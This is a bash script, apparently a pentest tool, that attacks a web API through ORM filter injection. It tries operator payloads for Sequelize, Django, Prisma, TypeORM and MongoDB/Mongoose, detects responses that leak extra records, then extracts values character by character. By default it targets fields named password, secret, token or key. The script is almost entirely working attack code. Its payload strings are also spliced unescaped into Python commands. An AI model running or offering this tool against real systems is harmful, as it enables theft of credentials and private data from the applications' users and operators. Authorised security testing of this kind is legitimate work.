#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") [OPTIONS] <target> <output_dir>

Test for ORM filter parameter injection and data leakage.

Arguments:
  target       Target URL (API endpoint)
  output_dir   Directory to store results

Options:
  -f <field>   Field name to test [default: auto-detect from response]
  -m <method>  HTTP method: GET or POST [default: GET]
  -A <token>   Auth token (Bearer)
  -C <cookie>  Cookie string
  -H <header>  Extra header (can be specified multiple times)
  -s <secret>  Known secret prefix to verify extraction (e.g., known first char)
  -h           Show this help message

Exit codes:
  0  Success
  1  General error
  3  Rate limit detected
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

FIELD=""
METHOD="GET"
AUTH_TOKEN=""
COOKIE=""
EXTRA_HEADERS=()
SECRET_PREFIX=""
TARGET=""
OUTPUT_DIR=""

while getopts ":f:m:A:C:H:s:h" opt; do
    case $opt in
        f) FIELD="$OPTARG" ;;
        m) METHOD="${OPTARG^^}" ;;
        A) AUTH_TOKEN="$OPTARG" ;;
        C) COOKIE="$OPTARG" ;;
        H) EXTRA_HEADERS+=("-H" "$OPTARG") ;;
        s) SECRET_PREFIX="$OPTARG" ;;
        h) usage ;;
        :) echo "[ERROR] Option -$OPTARG requires an argument." >&2; exit 1 ;;
        \?) echo "[ERROR] Unknown option: -$OPTARG" >&2; exit 1 ;;
    esac
done
shift $((OPTIND - 1))

TARGET="${1:-}"
OUTPUT_DIR="${2:-}"

if [[ -z "$TARGET" || -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] target and output_dir are required." >&2
    usage
fi

# --- Tool check ---
if ! command -v curl &>/dev/null; then
    echo "[ERROR] curl is not installed or not in PATH." >&2
    exit 5
fi

if ! command -v python3 &>/dev/null; then
    echo "[ERROR] python3 is not installed or not in PATH." >&2
    exit 5
fi

mkdir -p "$OUTPUT_DIR"
RESULT_FILE="$OUTPUT_DIR/orm_leak_results.json"
RESPONSES_DIR="$OUTPUT_DIR/orm_responses"
mkdir -p "$RESPONSES_DIR"

# Build common curl args
CURL_ARGS=(-s -m 30)
[[ -n "$AUTH_TOKEN" ]] && CURL_ARGS+=(-H "Authorization: Bearer $AUTH_TOKEN")
[[ -n "$COOKIE" ]] && CURL_ARGS+=(-b "$COOKIE")
CURL_ARGS+=("${EXTRA_HEADERS[@]}")

# --- Baseline request ---
BASELINE_FILE="$RESPONSES_DIR/baseline.json"
BASELINE_ARGS=("${CURL_ARGS[@]}" -o "$BASELINE_FILE" -w "%{http_code}")
BASELINE_CODE=$(curl "${BASELINE_ARGS[@]}" "$TARGET" 2>/dev/null || echo "000")
BASELINE_CONTENT=$(cat "$BASELINE_FILE" 2>/dev/null || true)

# Auto-detect field from response JSON
if [[ -z "$FIELD" ]]; then
    FIELD=$(python3 -c "
import json, sys
try:
    data = json.loads(open('$BASELINE_FILE').read())
    if isinstance(data, list) and data:
        data = data[0]
    if isinstance(data, dict):
        # Prefer sensitive-looking fields
        sensitive = ['password', 'secret', 'token', 'key', 'email', 'username', 'name', 'id']
        for s in sensitive:
            for k in data.keys():
                if s in k.lower():
                    print(k)
                    sys.exit(0)
        # Fall back to first string field
        for k, v in data.items():
            if isinstance(v, str):
                print(k)
                sys.exit(0)
except:
    pass
print('name')
" 2>/dev/null || echo "name")
    echo "[INFO] Auto-detected field: $FIELD" >&2
fi

echo "[INFO] Starting ORM injection tests against $TARGET" >&2
echo "[INFO] Target field: $FIELD" >&2
echo "[INFO] Baseline: HTTP $BASELINE_CODE" >&2

# --- ORM injection patterns ---
declare -A ORM_PATTERNS

# Sequelize
ORM_PATTERNS["sequelize_startsWith"]="filter[$FIELD][startsWith]="
ORM_PATTERNS["sequelize_like"]="filter[$FIELD][like]="
ORM_PATTERNS["sequelize_ne"]="filter[$FIELD][\$ne]="

# Django
ORM_PATTERNS["django_startswith"]="${FIELD}__startswith="
ORM_PATTERNS["django_contains"]="${FIELD}__contains="
ORM_PATTERNS["django_regex"]="${FIELD}__regex="
ORM_PATTERNS["django_ne"]="${FIELD}__ne="

# Prisma
ORM_PATTERNS["prisma_startsWith"]="\$where={\"${FIELD}\":{\"startsWith\":\""
ORM_PATTERNS["prisma_contains"]="\$where={\"${FIELD}\":{\"contains\":\""

# TypeORM
ORM_PATTERNS["typeorm_like"]="${FIELD}.like="
ORM_PATTERNS["typeorm_moreThan"]="${FIELD}.moreThan="

# Mongoose / MongoDB
ORM_PATTERNS["mongoose_regex"]="${FIELD}[\$regex]="
ORM_PATTERNS["mongoose_exists"]="${FIELD}[\$exists]=true"
ORM_PATTERNS["mongoose_gt"]="${FIELD}[\$gt]="
ORM_PATTERNS["mongoose_ne"]="${FIELD}[\$ne]="

FINDINGS=()
VULNERABLE_PATTERNS=()

IDX=0

for ORM_NAME in "${!ORM_PATTERNS[@]}"; do
    PATTERN="${ORM_PATTERNS[$ORM_NAME]}"
    IDX=$((IDX + 1))
    RESP_FILE="$RESPONSES_DIR/orm_${IDX}_${ORM_NAME}.json"

    # Test with empty string / wildcard
    if [[ "$ORM_NAME" == *"regex"* ]]; then
        TEST_VALUE=".*"
    elif [[ "$ORM_NAME" == *"exists"* ]]; then
        TEST_VALUE=""
    else
        TEST_VALUE=""
    fi

    # Build test URL
    if [[ "$METHOD" == "GET" ]]; then
        TEST_URL="${TARGET}?${PATTERN}${TEST_VALUE}"
        HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" "$TEST_URL" 2>/dev/null || echo "000")
    else
        TEST_URL="$TARGET"
        POST_BODY="${PATTERN}${TEST_VALUE}"
        HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" \
            -X POST -d "$POST_BODY" "$TEST_URL" 2>/dev/null || echo "000")
    fi

    RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
    RESP_SIZE=$(wc -c < "$RESP_FILE" 2>/dev/null || echo 0)
    BASELINE_SIZE=$(wc -c < "$BASELINE_FILE" 2>/dev/null || echo 0)

    # Detect anomaly: different response or more data
    ANOMALY=false
    ANOMALY_REASON=""

    if [[ "$HTTP_CODE" == "200" ]]; then
        # Compare response size
        if [[ "$RESP_SIZE" -gt "$BASELINE_SIZE" ]] && [[ "$BASELINE_CODE" != "200" ]]; then
            ANOMALY=true
            ANOMALY_REASON="Status changed from $BASELINE_CODE to 200 with more data"
        fi

        # Check if response has more array elements
        COUNT=$(python3 -c "
import json, sys
try:
    data = json.loads(open('$RESP_FILE').read())
    if isinstance(data, list):
        print(len(data))
    elif isinstance(data, dict) and 'data' in data and isinstance(data['data'], list):
        print(len(data['data']))
    else:
        print(1)
except:
    print(0)
" 2>/dev/null || echo 0)

        BASE_COUNT=$(python3 -c "
import json, sys
try:
    data = json.loads(open('$BASELINE_FILE').read())
    if isinstance(data, list):
        print(len(data))
    elif isinstance(data, dict) and 'data' in data and isinstance(data['data'], list):
        print(len(data['data']))
    else:
        print(1)
except:
    print(0)
" 2>/dev/null || echo 0)

        if [[ "$COUNT" -gt "$BASE_COUNT" ]]; then
            ANOMALY=true
            ANOMALY_REASON="Response count increased: $BASE_COUNT -> $COUNT"
        fi
    fi

    if [[ "$ANOMALY" == "true" ]]; then
        echo "[FOUND] ORM injection anomaly: $ORM_NAME - $ANOMALY_REASON" >&2
        VULNERABLE_PATTERNS+=("$ORM_NAME")
    fi

    FINDING="{\"orm\": \"$ORM_NAME\", \"pattern\": $(python3 -c "import json; print(json.dumps('$PATTERN'))"), \"anomaly\": $ANOMALY, \"reason\": $(python3 -c "import json; print(json.dumps('$ANOMALY_REASON'))"), \"http_code\": \"$HTTP_CODE\", \"resp_size\": $RESP_SIZE, \"resp_file\": \"$RESP_FILE\"}"
    FINDINGS+=("$FINDING")
done

# --- Boolean-based 1-char extraction ---
echo "[INFO] Starting boolean-based character extraction..." >&2
EXTRACTED_VALUE=""
CHARSET="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@._-+"

# Only attempt extraction if we found a vulnerable pattern
if [[ ${#VULNERABLE_PATTERNS[@]} -gt 0 ]]; then
    VULN_ORM="${VULNERABLE_PATTERNS[0]}"
    echo "[INFO] Using vulnerable pattern: $VULN_ORM for character extraction" >&2

    MAX_CHARS=20
    for POS in $(seq 1 $MAX_CHARS); do
        FOUND_CHAR=false
        for CHAR in $(echo "$CHARSET" | grep -o .); do
            EXTRACTED="${EXTRACTED_VALUE}${CHAR}"
            IDX=$((IDX + 1))
            RESP_FILE="$RESPONSES_DIR/extract_${IDX}.json"

            if [[ "$VULN_ORM" == *"django"* ]]; then
                TEST_URL="${TARGET}?${FIELD}__startswith=${EXTRACTED}"
            elif [[ "$VULN_ORM" == *"sequelize"* ]]; then
                TEST_URL="${TARGET}?filter[${FIELD}][startsWith]=${EXTRACTED}"
            elif [[ "$VULN_ORM" == *"mongoose"* || "$VULN_ORM" == *"mongo"* ]]; then
                TEST_URL="${TARGET}?${FIELD}[\$regex]=^${EXTRACTED}"
            else
                break
            fi

            HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" "$TEST_URL" 2>/dev/null || echo "000")

            if [[ "$HTTP_CODE" == "200" ]]; then
                RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
                if [[ -n "$RESP_CONTENT" && "$RESP_CONTENT" != "[]" && "$RESP_CONTENT" != "{}" ]]; then
                    EXTRACTED_VALUE="${EXTRACTED_VALUE}${CHAR}"
                    FOUND_CHAR=true
                    echo "[INFO] Extracted char at pos $POS: $CHAR (so far: $EXTRACTED_VALUE)" >&2
                    break
                fi
            fi
        done

        if [[ "$FOUND_CHAR" == "false" ]]; then
            echo "[INFO] Extraction complete at position $POS" >&2
            break
        fi
    done
fi

# --- Build final JSON ---
python3 - <<PYEOF > "$RESULT_FILE"
import json
import os

findings_raw = r"""$(printf '%s\n' "${FINDINGS[@]:-}")"""
findings = []

for line in findings_raw.splitlines():
    line = line.strip()
    if line and line.startswith("{"):
        try:
            findings.append(json.loads(line))
        except json.JSONDecodeError:
            pass

vulnerable = [f for f in findings if f.get("anomaly")]
extracted = "$EXTRACTED_VALUE"

output = {
    "scan_type": "orm_leak",
    "target": "$TARGET",
    "field": "$FIELD",
    "method": "$METHOD",
    "total_patterns_tested": len(findings),
    "vulnerable_patterns": len(vulnerable),
    "extracted_value": extracted if extracted else None,
    "findings": findings,
    "meta": {
        "baseline_http_code": "$BASELINE_CODE",
        "responses_dir": "$RESPONSES_DIR"
    }
}
print(json.dumps(output, indent=2, ensure_ascii=False))
PYEOF

echo "[INFO] Results written to $RESULT_FILE" >&2
exit 0
